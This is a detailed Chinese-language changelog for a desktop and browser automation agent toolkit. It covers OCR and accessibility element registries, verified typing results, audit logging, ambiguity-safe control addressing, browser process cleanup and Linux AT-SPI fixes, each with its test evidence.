## 0.1.7 — 2026-11-02

视觉元素解析从短板到能力链的一版：统一元素注册表（无障碍树 + OCR 合并、按窗口分段、
编号读动一致）接进 agent loop；浏览器 agent 的模型错误重试与审计保全；编号归一
（element_index 与注册表编号合成一套）。另含 type_text 回读裁决、MCP 原子工具审计
落盘、iframe 四坑 skill 文档、GitHub Actions 依赖升级。

### 编号归一：ui_elements 注册表的编号就是 window_state 的 element_index

`ui_elements` 注册表的编号语义归一（此前两套编号并存：window_state 的稳定 element_index vs 注册表每步重排的阅读号）：runner 改用**每窗口** `snapshot_window` + `observe_group(window_id)`——与 `window_state` 完全同源同 scope，同一控件两处看到的编号必然相同。呈现按窗口分段（`# window` 段头），段内编号读动一致；不可寻址的 OCR 文本渲染为无编号 `- ` 行（id 0 = "不可寻址视觉元素"哨兵，可重复），不冒充可 invoke 的地址；`filter_relevant` 裁剪**保留原 element_index**（空洞是正常形态，与 window_state 退役编号同型）；`run_dir` 产物新增 `elements-step-NN.txt` 供对账审计。`AccessElement` 增 `address` 字段。#37 身份寻址的签名/退役/保号机制零改动——runner 只是消费其公开分配函数。

### 浏览器 agent 的模型错误重试与审计保全

模型回错一次不再整轮中止：非法 JSON、空回复、动作解析失败三类内容错误与传输错误共用每步 3 次的有界重试（退避 700ms×2^attempt），内容重试自动附加修复提示让模型改答；重试耗尽本轮以 `Failed` 终态收场——steps.jsonl 有终态 Fail 记录、outcome.json 正常落盘（此前 outcome.json 缺失、审计链断）。每次重试记 warn（第几次、错误类、截断回复原文）。推理回退、4xx 不重试等既有语义不变。

### 注册表接进 agent loop：`run_task` / `run --ui-elements`（#18 P1-1 接线）

`ui_elements` 开关（默认 **false**，现有行为零变化）给 vision 每步附带**统一元素注册表**：
无障碍树控件（depth-1 快照映射为归一化元素，role 随行）+ 当帧 OCR（复用同一张截图，
后端走 `CUA_HUB_OCR_BACKEND`）经 B4 合并成阅读序编号的无坐标文本，注入模型提示。
**编号只用于读**——动作仍按 `window_state` 的 element_index 或 target 寻址，块头明示，
两套编号不混用。`Observation` 增 `ui_elements` 字段、`Element` 增 `role`（serde 向后兼容）。
真机证据：实屏注册表 2720 字符 15 元素（控件 + OCR 中文识别混排），零坐标泄漏。

### 视觉元素解析契约层：新 crate `cua-engine-perception`（#18 P1-1 批次 B1）

元素表契约——元素带稳定编号、0–1 归一化 bbox、`kind`（text/icon）、`interactivity`、
`content`、`source`（ocr/detection/merge，路由层可据此加权）；重复编号拒绝（模型答"3"
必须恰好指一个框）。模型视图**结构上不含任何坐标**——模型只报编号，坐标由引擎自查，
"坐标永不经模型之手"由类型保证而非提示词约束。SoM 标注图渲染：框 + 数字标签
（内置 3x5 点阵字体，零新依赖），输入不被就地修改，越界框的轮廓贴边截断。

本条只是库能力，MCP/CLI 工具面无任何变化。几何合并规则（B2）已接入：OmniParser
`remove_overlap_new` 的保真移植——包含感知 IoU（标准 IoU 与两个包含比取最大）重叠时
保留小框、图标内的 OCR 文字并入该图标 content（文字为真值）、落在文字框内的图标按
检测假阳性丢弃；对原版的两处有据偏离（同一 OCR 文字只吸收一次、拼接无尾随空格）
以单测钉住。OCR 锚定（B3）已接入：`OcrBackend` trait + 双后端（Windows 用系统
Media.Ocr 零部署，Linux 用 tesseract CLI；`CUA_HUB_OCR_BACKEND` 选
auto/windows/tesseract/none）+ `OcrBox.confidence` 置信度契约；SOC 的三个实现毛病
逐条修正——多命中不再隐式取最后一个（歧义显式列出候选、按置信度排序）、置信度阈值
过滤、未命中返回普通值不抛异常；Windows 语言包缺失显式报"缺语言包"而非空结果。
统一注册表（B4）已接入：无障碍树控件与 OCR 文字合并——控件优先（语义真值）、OCR
落入无名控件框的并入其 content（无名按钮的救星，跨控件时选最小容器）、输出按阅读
顺序统一编号、`filter_relevant` 按 task 关键词裁剪大桌面（命中优先、余量保底）；
契约随批演进：`ElementKind` 增 `control`、`Source` 增 `access`。

### `type_text` 的答复改成回读裁决（不再只报发送字符数）

以前 `type_text` 成功时只回 `typed 334 chars`。这个数字描述的是**发出去多少键**，
不是**字段里进了多少字**，而这两件事在网页富文本编辑器上会分叉：实测一次 334 字的
输入，页面自己的计数器只动了 11，工具却报全数成功。调用方据此继续往下做，
直到最后核对才发现整段没进去。

现在输入前后各读一次焦点元素的文本（`focused_element().value`），比对后给出
`typed N chars; effect=changed|unchanged|unverifiable`：

- `changed` — 字段内容确实变了，并附末 24 个字符供确认（长值只回显尾部，不整段倒灌）
- `unchanged` — 字段与输入前逐字相同，**这条就是过去的"静默失败"**
- `unverifiable` — 焦点控件不暴露可读文本（网页 iframe、密码框），或该平台读不到焦点

判据是"前后两次读数是否相同"，不是"字段里有没有出现我打的字"：后者会被自动补全、
输入法合成、光标落在文本中部三种情况误判成成功。读不到时明确说读不到，
不拿发送计数冒充效果——这与 `browser_task` 的 CDP 路径早先采用的
`[verified: value reads as sent]` 是同一标准，桌面原语这次补齐。

审计侧无需改动：`determine_audit_effect` 已按 `effect=` 字样解析，
`mcp_audit.jsonl` 从此对 `type_text` 记录真实档位而非一律 `unverifiable`。

### 文档：新增 Web content and iframes 一节（实测四条坑）

- `integrations/skill/SKILL.md` 增补 **Web content and iframes**：把一次网页富文本
  作业实操中实测到的四条"返回值不撒谎但不是那件事"写进规矩——`typed N chars` 只证明
  发出不证明落地、被遮挡窗口的 `capture_window` 哈希可能回旧帧、`window_state`
  读树会把焦点从 iframe 抢回外层 `RootWebArea`、用户改窗口尺寸/缩放后坐标失效而
  `window_input` 不会报错。并写明两条推论：页面内**加字可靠、删字不可靠**
  （`ctrl+a`+`Delete` 两次都报成功但只生效一次），以及不要把坐标点击与 `key`
  步骤混进同一条 `then`（会被外部输入守卫按"真人接管"暂停，该改用法而非改守卫）。
  `How to work` 第 4 条 Verify 加一句交叉引用，避免两处规矩打架。

### 审计与路由：MCP 原子工具统一审计落盘与 Access 引擎窄提示路由（issue #14）

- **MCP 原子工具统一审计落盘**：`call_tool_single` 为每一次原子工具调用追加记录一条 JSONL
  审计记录（包含时间戳、工具名、脱敏参数、ok/failed、effect）；严格保证脱敏规则，参数值仅记录类型
  与字符/数组/对象长度，绝不落地剪贴板全文、token、密码或完整观测文本；`replay_run` 重放同样落盘
  并明示 `replay: true`；落盘错误仅 warning 记录，不阻断工具调用且不更改返回值与 MCP 字段定义。
- **Access 引擎窄提示路由**：在 Code 与 Browser 提示词之后、默认 Vision 之前新增窄 `access_hints`
  （"无障碍"、"accessibility"、"uia"、"at-spi"、"控件"），命中后主路由为 Access 且配置 fallback 为
  `[Vision]`；常规桌面任务（如"打开记事本输入 hello"）保持走 Vision，Code/Browser 提示词与显式 forced 规则优先；
  同步修正 README 引擎状态口径。
- **Fail 变更状态分类核验**：确认 `Action::Fail.is_mutating() == false` 语义与回归测试 `a_failed_run_did_not_modify_the_machine` 持续在列且通过。

### 浏览器 agent：输出上限可配（PR #41）

`max_tokens` 原先写死 700。现在按 **单次参数 > `CUA_HUB_BROWSER_MAX_TOKENS` > 700** 取值，
不配置时行为与之前完全一致。只限制作答长度，模型、温度与消息结构未动。

### 浏览器 agent：鼠标指示（本 PR）

点击和输入前，先把真实光标移到目标元素上停约 300ms，让守在屏幕前的人看得见工具要动哪里——
此前浏览器路径走 JS 点击与 CDP 合成事件，从头到尾不碰系统光标。

- 开关：`browser_task` 的 `indicate_mouse` 参数 > `CUA_HUB_BROWSER_INDICATE_MOUSE` > **默认开**
- 只移动光标：不按键、不抢焦点、不写进 steps、不参与回读裁决与风险判定
- `dry_run`（没有动作可指）与 headless（屏幕上没有窗口可指）自动跳过；连不上窗口几何或
  换算不出屏幕坐标时也只记一条日志，动作照常执行
- 单位边界：页面只会说 DIP，引擎也输出 DIP，乘回物理像素由提供光标移动能力的一侧负责


桌面与浏览器动作都改成"回读到什么就报什么"的一版：click/type 给 changed/unchanged/unverifiable，
type 对不上直接 FAILED；身份寻址按 target 现解析，歧义报错、绝不取第一个；滚动内化进动作，
自定义控件与 UEditor iframe 的类名/焦点协议化；另加质量门、并发保护和浏览器风险门。

### 身份寻址：歧义报错，解析到的节点就是动手的节点（PR #37）

`find_control` / `invoke_control` / `set_control_text` / `control_state` 以前按名字找，
引擎在同名里挑"更像能点的"（AT-SPI 的 `role_priority`）或按固定控件类型顺序
`FindFirst`（UIA 的 50000/50011/50007）。那等于替调用方猜：猜错时点击落在对方从未点名的
控件上，而且调用方无从得知。

现在四个工具接受 `target`：`name`（不区分大小写子串、`re:` 正则、或
`id:<AutomationId>`）加可选 `role` / `container` / `nth`（0 起）。命中多于一个**一律报错
并列出候选**，由调用方用 role/container/nth 说清楚；字符串 `name` 仍是
`{"target":{"name":...}}` 的简写，两者同时给会被拒绝。`id:` 走同一套匹配（精确、非前缀），
空名的 Win32 控件地址不变。

解析与动手是**同一个节点**：AT-SPI 用走到的 `(bus name, object path)`，UIA 用
RawViewWalker 走到的元素，解析之后不再按名二次查找（二次查找会把一个已经有歧义的问题
再问一遍可能已经变动的树）。UIA 的候选限制在 control element，与 `window_state` 展示的
集合一致；`ancestors` 最近优先，供 `container` 过滤。

- **行为回退的纠正**：`find_control {name: probe-ambiguous}` 从"返回按钮"改为报歧义；
  `{target:{name:"probe-ambiguous",role:"Button"}}` 才拿到按钮。`linux-atspi-runtime.py`
  用这两条钉住，`aligned` 与 `mismatch` 两个场景都跑。红 run
  [40208064523](https://github.com/jsshwqz/cua-hub/actions/runs/40208064523)，绿 run
  [40210705098](https://github.com/jsshwqz/cua-hub/actions/runs/40210705098)（67 PASS / 0 FAIL）。
- **连带变化**：`name` 是子串，所以 `probe-menu` 同时命中 `probe-menu-item`。运行时脚本
  那条 invoke 改为 `{target:{name:"probe-menu",role:"ToggleButton"}}`，不再依赖"精确名
  优先"这条已删除的隐含规则。真实桌面同理：`开始` 会同时命中两个 `开始学习` 链接，现在
  报歧义而不是替你选"开始"按钮。
- 截断的 walk 继续报 `did not reach`（不是"没有这个控件/没有这个模式"）；歧义与 `nth`
  越界明说重跑不会改变。两个后端共用同一套措辞。
- **代价（不藏在"更准"后面）**：Windows 动作从按名 `FindFirst` 改为每次动作走一遍树。
  本机 Windows 10、约 2300 个 control-view 节点的桌面、debug 构建、单轮测量：`find` 约 15s；
  同轮同规模的 control-view 快照约 14s——成本在树的大小，不在 walker 本身。共享机上有
  并发任务，这组数字用于说明量级，不作为基准；release 未单独取数。
- 本机 Windows workspace 测试 192 passed / 2 ignored；`cargo fmt --check` 与
  `clippy --all-targets -D warnings` 干净；CI `test (ubuntu-24.04)` / `test (windows-latest)`
  在 47ce157、f520201 与最终提交上均绿（Linux 侧计数以 CI 自己的输出为准）。

### 修复：Anthropic 会话被解析失败的 tool_use 毒化（issue #9）

一个不支持的动作原本会**让整个任务必死**。`computer_20250124` 的
`left_mouse_down` / `left_mouse_up` 等没有对应的 `Action`，走 `Err` 分支时只打一条
`warn` 就丢弃——但含它的 assistant 消息已经进了历史，Anthropic 要求
**每个 `tool_use` 必须有配对的 `tool_result`**，于是下一步的请求必然 400，
而 400 不在重试白名单里，此后每一步都带病发送。

现在把"链是否完整"变成结构不变量，而不是散在各分支里的 if：

- 一轮 assistant 内容被分成三个桶——可执行的（取第一个跑）、同轮多余的要**确认但不执行**、
  不能执行的要**回错误结果**（`is_error: true` + 写明是哪个动作不支持，模型据此自我纠正）。
  三个桶覆盖全部 id，不存在"被丢掉的 tool_use"这个状态。
- 回填时截图仍然附上：默认挂在被执行的结果上，若这一轮什么都没跑成则挂在第一条错误结果上——
  否则模型是"闭着眼睛"重复同一个错误。
- **被拒绝的动作优先于 `TASK_COMPLETE`**：同轮里既有被拒的 tool_use 又有完成文本时，
  先把历史补合法，不能直接结束任务留下残缺链。
- `take_ack` 现在只要"有东西要答"就触发（原来必须有已执行的动作才回填，
  整轮全是解析失败时连触发点都没有）。

### 测试与验证

- Anthropic 侧 `parse_tool_input` **此前零测试**（OpenAI 侧有 4 个），补 7 项：
  各动作映射（含 `double_click`→`double`、scroll 方向与符号）、**缺参数必须拒**
  （`left_click` 无坐标不能退化成点屏幕左上角）、不支持的动作报错里要带动作名、
  以及上面那条链完整性不变量的三种情形（混轮 / 整轮全拒 / 被拒与 TASK_COMPLETE 同轮）。
- workspace 测试 **95 → 102**。
- **端到端复现不需要 API key**：`tests/anthropic-pairing/stub.cjs` 是一个本地桩，
  它按官方规则校验每个请求——请求里有未配对的 `tool_use` 就回 400。
  `./tests/anthropic-pairing/check.sh <cua-hub 路径>` 会跑一次任务并打印每轮的配对情况与裁决，
  两向都实测过：

  | 传给 check.sh 的二进制 | 结果 |
  |--------|------|
  | 已发布的 0.1.5（`dist/cua-hub.exe`） | exit 1：`WARN ignoring unparsable tool call` → 下一步 `HTTP 400 … each tool_use block must have a corresponding tool_result`，桩日志 `unanswered=["tu_down_1"]`，裁决 "issue #9 present" |
  | 本次修复 | exit 0：`WARN no executable tool call this turn; answering the rejected ones next step` → 第二个请求 `paired=["tu_down_1"] unanswered=[]`，任务完成，裁决 "issue #9 fixed" |

  **真实模型那一格仍未验证**（本机无 `ANTHROPIC_API_KEY`）；桩只保证消息形状符合 API 的校验规则，
  不能证明真实模型在同一情形下的行为完全一致。
- #15（关键路径测试缺口）里的"vision 侧解析零覆盖"这一项随之关闭。

### 修复：浏览器 launch 失败与正常收尾都残留进程和 profile（issue #10）

`launch()` 在 `spawn` 之后任何一步失败（devtools 端口没起来、找不到 page target、
websocket 连不上）都是直接 `?` 返回。此时 `Child` 还没进 `BrowserSession`，而唯一的
清理写在 `BrowserSession::Drop` 里——失败路径根本构造不出 session；`std::process::Child`
drop 时又不杀进程，于是浏览器进程和它的 profile 目录双双留下。

- **所有权提前**：spawn 成功的一刻就把进程与目录交给 `PendingBrowser` 守卫，只有
  `commit()` 能把它们移交给 session；没 commit 就 drop，则杀掉、reap（不 reap 在 Unix 上
  留僵尸）、删目录。`launch` 里不存在"已经 spawn 但没人负责"的窗口了。
- **profile 不可能再被复用**：旧名 `cua-hub-browser-{pid}-{port}` 既可预测、又被
  `create_dir_all` 静默复用——上一次泄漏的目录（连着页面状态）会直接给下一次运行用，
  `lib.rs` 声称的 isolated profile 在失败路径上并不成立。现在名字是
  pid + 进程内计数 + 亚秒时钟，且用 `create_dir` 创建：名字已存在就换下一个，绝不接手。
- **`Child::kill()` 杀不到真正的浏览器**（真机量出来的，issue 里没写）：Edge 的 spawn
  目标会 re-exec 出浏览器主进程、自己退出。本机一次**正常收尾**的 smoke 之后仍剩
  8 个 msedge 进程和 1 个 717 文件的目录——我们杀的是那个已经退出的中间进程，
  `remove_dir_all` 因目录被占用而失败，又被 `let _` 吞掉。收尾因此改为：按
  `--user-data-dir` 反查"仍在用这个 profile 的浏览器进程"并杀掉（这个路径只有我们会
  生成，碰不到用户自己的 Chrome），再带重试删目录；实在删不掉就 `warn` 写明它留在
  临时目录，不再假装清理成功。Linux 用 `/proc/*/cmdline` 反查，不引入新依赖。
- 三条失败路径（devtools 没起来、找不到 page target、websocket 连不上）的错误现在都带上
  被杀进程的 pid（如 `debugger never came up for pid N`）。
  没有它，"`CUA_HUB_BROWSER` 指错路径"和"浏览器起来了但没响应"长得一模一样。

### 测试与验证（issue #10）

新增 8 条测试（7 条随 `cargo test` 跑，1 条要本机有浏览器、默认 `--ignored`），
workspace 执行数 **102 → 109**。

**进程存活以操作系统为 oracle**：`Child` 句柄会被 move 进守卫并被 Drop 消费掉，之后
没有任何类型还能告诉我们它死没死，所以直接查进程表（Windows `tasklist /FI "PID eq N"`，
Unix `kill -0`）——不是"句柄没了"这种同义反复。

| 改动 | 结果 |
|------|------|
| 把守卫的 `Drop` 改成空实现 | `a_dropped_guard_kills_a_live_child_and_removes_the_profile` 与 `a_failed_launch_leaves_no_profile_behind` 同时红：`pid 18232 outlived the guard that owned it`、临时目录列表里多出条目 |
| 把 `claim_profile_dir` 退回 `create_dir_all` | `a_stale_profile_is_never_adopted` 红：`an occupied profile directory was handed out again` |
| 把收尾改回"只 kill 句柄 + 删目录" | 真机那条 `--ignored` 红：`profile "D:\\Temp\\cua-hub-browser-10920-0-222119000" survived the session drop` |
| 修复后 | `cargo test -p cua-engine-browser` 13 过 1 ignore；`-- --ignored` 真机过；`browser_smoke`（走真实 session 收尾）前后对照 **8 进程 + 717 文件目录 → 0 + 0** |

已知边界：CI 上没有浏览器，`a_real_browser_session_leaves_nothing_behind` 只能真机跑
（`cargo test -p cua-engine-browser -- --ignored`）；Windows 上的反查每次收尾起一个
PowerShell 进程（约 0.2~0.5 秒），只发生在 session 结束时；macOS 没有反查手段，
仍只有 `Child::kill()`。profile 目录若始终删不掉，现在只警告不谎报，残留目录需要人工
或后续的统一清理来收——本次没做自动清扫旧目录，避免误删。

### 修复：Linux 无障碍匹配的三处静默错误（issue #11 第一批）

审计里的 Linux 问题不是一条，这批先做**不需要真图形会话也能判对错**的两条，再把两条
"静默缺位"改成有信号的；剩下要真机的（`GetState`、遍历超时、invoke 效果校验）留在下一批。

- **同名控件选错**（`atspi.rs` 的 `find`）：精确命中即 `return true` 结束整棵树，先到的
  同名控件胜出。GTK 的按钮自带一个同名的 label 子节点，于是 `find_control` 完全可能返回
  一个**没有动作的 Label**，调用方照着它的位置去点才碰得到按钮。Windows 侧按
  [Button, MenuItem, ListItem] 的角色优先级选，两侧行为不一致。现在把决定权收进 `pick()`：
  遍历到的节点**全部看完**再判，精确优先于部分匹配，同桶内更可执行的角色胜出，
  并列时取先见到的（编号不会因两次观测顺序抖动而换人）。
- **空名字的应用匹配任何查询**（`app_matches`）：反向包含那条腿问的是 `want.contains(c)`，
  而 `c` 是空串时对任何 `want` 都成立——没设置程序名的应用（Python 脚本、部分 Electron）
  因此命中每一次查询，`snapshot_window` 可能选错窗口。空候选现在直接跳过。
- **`state()` 在 Linux 恒 `Ok(None)`**：`None` 在契约里的意思是"这个控件没有状态可读"，
  真实情况却是"我们还没去读"。混起来会让依赖它的调用方错误降级成坐标点击。改为返回新增的
  `Error::Unsupported`；原注释里"AT-SPI 不把状态暴露为属性"的说法也是错的
  （`org.a11y.atspi.Accessible.GetState` 读得到），一并改掉——实现留到能真机验证的下一批。
- **`focused_element` 同理**：非 Windows 从 `Ok(None)` 改为 `Err(Unsupported)`。
  `window_state` 把它当参考信息，那里仍是 null，但**多带一个 `focused_element_note`**
  写明"读不到"而不是"没有控件持有焦点"；README 与 SKILL 的相应口径同时改掉。

### 测试与验证（issue #11 第一批）

- 新增 5 条纯函数测试（`pick` 的四种选择情形 + `app_matches` 的空名）。`atspi.rs` 在每个
  宿主上都编译（只有非 Windows 才会被调用），所以这些断言本机也跑；workspace 执行数
  **109 → 114**。
  **两处负控实测**：把早停塞回 `pick` 的循环 → `the_button_wins_over_the_label_listed_before_it`
  红（`left: "Label" / right: "Button"`）；去掉空名守卫 → `a_nameless_application_matches_no_query`
  红（`assertion failed: !app_matches("", "", "thunar")`）。
- **端到端的那条控制在 CI 图形作业**：GTK probe 现在放了一个裸 Label 和一个**同名** Button，
  且 Label 先被深度优先遍历到；`linux-atspi-runtime.py` 断言 `find_control` 返回
  `control_type == "Button"`。纯函数测试锁的是 `pick` 内部的决策，而修复前的早停发生在
  `walk` 的回调里——那一层只有真树能暴露，所以两边都要。PR 的提交顺序就是
  "先加断言（应当红）→ 再修（应当绿）"，CI 记录即证据。

### 修复：Linux 上"找不到浏览器"（issue #11 第 1 项）

`find_browser()` 的 Linux 候选是**相对名**（`chromium`、`google-chrome`…），命中判断用的却是
`Path::exists()`——相对名的 `exists()` 查的是**当前工作目录**，不是 PATH。审计的真机实证写在
issue 里：机器上装着 `/usr/bin/chromium`，不设 `CUA_HUB_BROWSER` 时 launch 直接报
"no Chrome/Edge found"，设上之后 `browser_smoke` 全套通过。引擎从头到尾没问题，卡在发现环节，
Linux 开箱不可用。

- 现在按 shell 找可执行文件的方式找：绝对路径直接判，裸名到 `PATH` 的每个目录里找，
  命中后返回**绝对路径**（这样 spawn 用的是真路径，报错里给的名字也对得上）。
- "存在"改成"可启动"：必须是文件，且在 Unix 上还必须有执行位。`CUA_HUB_BROWSER` 指到一个
  目录以前算命中（目录的 `exists()` 也是真），现在不算——并且会 `warn` 写明"这个变量设了
  但不可启动，已忽略"，不会让人对着 "no Chrome/Edge found" 去猜自己打错了路径。
- `PATH` 里的空项等价于"当前目录"，直接跳过——那正是这次要替换掉的语义。

### 测试与验证（issue #11 第 1 项）

`a_bare_browser_name_is_found_through_path` 在自己的临时目录里种一个假浏览器，把这个目录当作
唯一的 PATH 传给 `resolve_candidate`——**不碰进程环境**，所以并行安全。断言三件事：裸名能找到、
找到的是绝对路径、同名目录不算可执行。

两处负控分别把实现退回：

| 退回 | 变红 |
|---|---|
| 只对候选本身 `exists()`（= 修复前语义） | `a bare name listed in PATH must resolve to the planted file` |
| PATH 遍历改用 `exists()` 而不是可执行判断 | `assertion left == right failed: a directory is not an executable`，`left: Some("...cua-hub-lookalike.exe") right: None` |

**Linux 真机那一格要由验收方复现**：本机是 Windows，那条命令跑不了。在一台装了 chromium 的
Linux 上**不设** `CUA_HUB_BROWSER` 直接
`cargo run -p cua-engine-browser --example browser_smoke`——修复前报 "no Chrome/Edge found"
（issue 里已实证），修复后应 `BROWSER_SMOKE_OK`。

### 新增：Linux 也能读控件状态（issue #11 第 3 项）

`control_state` 原先只有 Windows 有实现。Linux 侧先是用 `Ok(None)` 蒙（等于宣称"这个控件
没有状态"），#25 里改成明确的 `Unsupported`，这一批接到
`org.a11y.atspi.Accessible.GetState` 上。

- **签名**：`GetState` 无入参，回 `au`——一串 u32 位掩码，按 `AtspiStateType` 的**序号**排。
  于是序号直接当位下标用，32 及以上落在第二个字（`INDETERMINATE=32` 就是词 1 位 0）。
  序号表是照 at-spi2-core `atspi-constants.h` 的枚举顺序**数**出来的：第一次抓文档给的
  VISIBLE / HORIZONTAL 各差一位，改用原始头文件重数才对上。错位不会报错，只会把一个状态
  读成另一个（把 collapsing 读成 checked 这种），所以这份表必须有独立证据撑着。
- **字段口径与 Windows 对齐**：`toggle` 是 `on` / `off` / `indeterminate`，`expanded` 是
  `expanded` / `collapsed` / `partially_expanded` / `leaf`，全小写——调用方在两平台看到同一套
  字符串，不用分支。
- **没观察到的事不写进结果**：`toggle` 只在控件自称可勾选时才出现（置了 CHECKABLE、已置
  CHECKED、或角色本身就是 CheckBox/RadioButton）；否则每个按钮都会带一个 `off`，那是在陈述
  一件我们没读到的事。`value` 与 `range_value` 仍是 `None`：文本在 Text 接口后面，滑块的数值
  在 Value 接口后面，这批都没查。
- `enabled` 取 SENSITIVE（"用户能操作它"），`offscreen` 取 `not (VISIBLE and SHOWING)`。
  两者刻意分开：滚出可视区的控件依然 enabled，把 offscreen 当 disabled 用是另一个错。
- 读状态**不再要求控件有非零矩形**——offscreen 恰恰是这种控件要报的答案。

### 测试与验证（issue #11 第 3 项）

- 5 条纯函数测试：位序号解码、`toggle` / `expanded` 的门控、offscreen 不等于 disabled、
  INDETERMINATE 落在第二个字、回包字数不足时是 miss 而不是 panic。这些本机就绿
  （`atspi.rs` 在每个宿主上都编译）。
  写夹具时我自己错过一次：把 CHECKABLE 塞进了按钮的状态集，"按钮不该有 toggle"当场红——
  红的是夹具不是实现；已改成两条都断言：不自称 CHECKABLE 的按钮没有 `toggle`，
  自称 CHECKABLE 的按钮**要**被采信。
- **红/绿排在 CI 的历史里**：提交 `c138cee` 只有断言、没有实现，`Linux AT-SPI runtime`
  （run `40108824986`）应当红在 `control_state reads the check box as off`；实现提交转绿。
- **独立 oracle**：probe 应用把自己每次 `toggled` 信号（GTK 的直接事件，不经过无障碍总线）
  写进第二个文件，脚本断言它恰好是 `["1"]`。少了这一条，"读回来的 toggle 变了"完全可能是
  我把序号解错、恰好命中另一个被置位的状态——控件自己的说法和总线的数字必须分开证。

### 新增：读不到的部分要说出读不到（issue #11 第 6 项）

`atspi.rs` 的遍历原先把所有 zbus 错误咽掉：每个节点串行发 4~5 个 blocking 调用、不设超时
（走 D-Bus 默认的 ~25s），失败就留空字段继续走。后果比"慢"更糟——一个卡死的应用会让树
**看起来是完整的**，只是少了它的子树，调用方据此得出"这个应用里没有那个控件"。

按定下的契约改成**带诊断的部分成功**：

- `UiSnapshot` 多一本 `unreadable` 账：每个读不到的子树记下 bus 名、AT-SPI 对象路径
  （就是索引注册表用的那个标识）以及是哪几个读没应答（`name` / `role` / `children` /
  `extents`）。节点仍按能读到的部分返回，少掉的部分不再无声。
- **把"没人答"和"这个控件没这个接口"分开记**：`UnknownInterface` / `UnknownProperty` /
  `NotSupported` 不记账——没有这条区分，每个 panel 都会变成故障，真卡死的应用反倒被淹掉。
  分类器写成"去空格再比"，因为同一次失败有两种措辞：
  `org.freedesktop.DBus.Error.UnknownInterface` 和 `No such interface ... on object`。
- **一次读最多等 1200ms** —— 但**不是**靠 `method_timeout` 做到的。zbus 5 的 blocking API
  没有客户端应答超时：`Proxy::call` 与 `blocking::Connection::call_method` 都只是
  `block_on` 那个 async 调用，而 `Builder::method_timeout` 只在 async `Connection::call`
  里被读取，blocking 类型不暴露那个方法。真机实测（run `40118056194`）：对端被 `SIGSTOP`
  之后，设了 `method_timeout(1200ms)` 的连接**连 180s 都没回来**。
  所以期限改在这里实现：每次节点读跑在一个持有连接克隆的工作线程上，调用方只等
  `CALL_TIMEOUT`，超时就把这棵子树记成读不到并继续。**代价说清楚**：那次跑着的线程没法取消，
  会停在 socket 上；因此加了一个 30s 的"这家人聋过"名单，同一 bus 在窗口内不再敲门——
  把一个装死应用的成本从"每次观测漏一个线程"压到"每 30 秒最多一个"。
- 整棵树的遍历另有一个 6s 的总预算（`WALK_BUDGET`），超了就停下并点名第一个**没被尝试**的节点。
  单次期限管不住"200 个节点 × 每节点若干次调用"，总预算才管得住。
- 输出口：`accessibility_tree` 的文本尾部加 `! parts of this tree were not read:`
  （最多点名 6 条，其余只给条数）；`window_state` 的 `accessibility` 里多一个
  **只在有情况时**出现的 `unreadable` 键。

Windows（UIA）那侧**没有**同一本账：`unreadable` 恒空，代码里写明原因（审计这条的范围就是
AT-SPI，UIA 的失败面要另立一条），不假装两平台一致。

### 测试与验证（issue #11 第 6 项）

- 5 条测试（每个宿主都编译）：两种"接口缺失"措辞都不该进账、`NoReply`/timeout/
  `connection closed` 必须进账且长度受限、`shorten` 只留一行截到 160、账本点名 6 条后
  仍报剩余条数、以及**永不返回的读会被期限截下且同一 bus 在冷却窗口内不再重试**
  （这条不要真总线，用一个死循环闭包就能证）。
- 分类器第一版把 `UnknownMethod` 漏了，CI 的健康树因此出现误报（`[:1.19] extents:
  UnknownMethod: Method "GetExtents" … does not exist`——那是没有 Component 接口的应用根节点，
  而同一行输出里 `[:1.20] no reply within 1200ms` 才是真装死的那个）。补 `UnknownMethod` /
  `UnknownObject`，并加一条**反向断言**：健康的窗口必须什么都不报。缺了它，一个喊狼来的
  分类器照样全绿。夹具用的是那条真回复的原文。
- 动作路径（`invoke_control` / `set_control_text` / `control_state`）当时**仍未包期限**，
  对装死的应用会挂住不返回——不在"加了超时"这句话里混过去。下面一节把它闭合了。
- **端到端红/绿排在 CI 图形作业里**：新阶段起两个 probe，`SIGSTOP` 其中一个，再取桌面树，
  断言① 活着那个应用仍在树里（不是整次失败）、② 输出点名读不到的部分、③ 整体耗时 <10s、
  ④ 先用纯 X11 的 `list_windows` 证明服务器还活着。
  **这两条"红"都不是我原先预测的样子，记录如下**：只放断言的那次（run `40115985180`）
  不是断言红而是**崩在 180s 读超时**——原因是 harness 自己从不读服务器 stdout 管道，
  日志填满 64KB 后把服务器堵在写操作上，跟 AT-SPI 无关；修好管道之后，用了
  `method_timeout` 的那次（run `40118056194`）**同样 180s 不回来**，才暴露出 zbus 5
  blocking 路径根本没有客户端超时。换成工作线程期限后（run `40119297316`）五条断言全绿、
  耗时 1.2s，但同一份输出里冒出一条误报（见上）。①在所有修复前版本上都是**通的**——
  这不是断言写错，而是这个 bug 的形状：观测"成功"返回，只是静默少了东西。

### 修复：没走到 ≠ 没有那个模式（issue #11 第 7 项）

`snapshot` / `find` 用调用方传的节点上限，`invoke` 与 `set_value` 却各自写死 600/10；
而公共文档把 `Ok(None)` 讲成"这个控件没有该模式"，调用方拿到 `None` 就降级成坐标点击。
两者合起来的结果是：**桌面太大、还没搜到目标** 和 **控件真的不支持该模式** 共用同一个答案，
前者会被点到错地方。

- 新增 `invoke_with` / `set_value_with`：上限交给调用方；默认仍是 600/10，且常量收敛到
  `DEFAULT_ACTION_NODES` / `DEFAULT_ACTION_DEPTH` 一处。`invoke_control` 与 `set_control_text`
  两个工具接受可选 `max_nodes` / `max_depth`。
- **搜遍没找到、而且遍历是被截断的 → 返回 `Err`**，里面写清走了几个节点、深度多少、
  `max_nodes` 多少、树仍然截断，并直接点名要防的那次误读："这不是'控件没有该模式'"。
- `Ok(None)` 的意思因此收窄成它本该表达的：走到了那个控件，它没有该模式。
- Windows 的 UIA 遍历不按节点预算走，`_with` 的数字在那边**被忽略**而不是假装生效，代码写明。
- 这条错误改用它自己的 `Error::Lookup`。第一版借的是 `Error::Capture`，CI 真机输出因此长成
  `capture failed: did not reach set_value on "probe-entry" …`——内容对、帽子错，
  读的人会以为截图环节出了问题。断言现在同时钉住这个前缀。
  （这个类型是第 6 项的后续提交 `f2bdf76` 为"没人答"新建的：两种误读最后要的是同一顶帽子，
  本支只是把 `capped()` 接上去。）
- 文档把三种答案一次写清（`README.md` 的工具表 + `integrations/skill/SKILL.md`）：
  `did not reach` = 预算不够、`did not get an answer` = 那个应用没回话、
  只有走到控件后的 `None` = 真的没有该模式。前两种都明写了"不是降级成坐标点击的理由"——
  第 7 项要防的误读发生在调用方读到的那句话上，光改返回值不够。
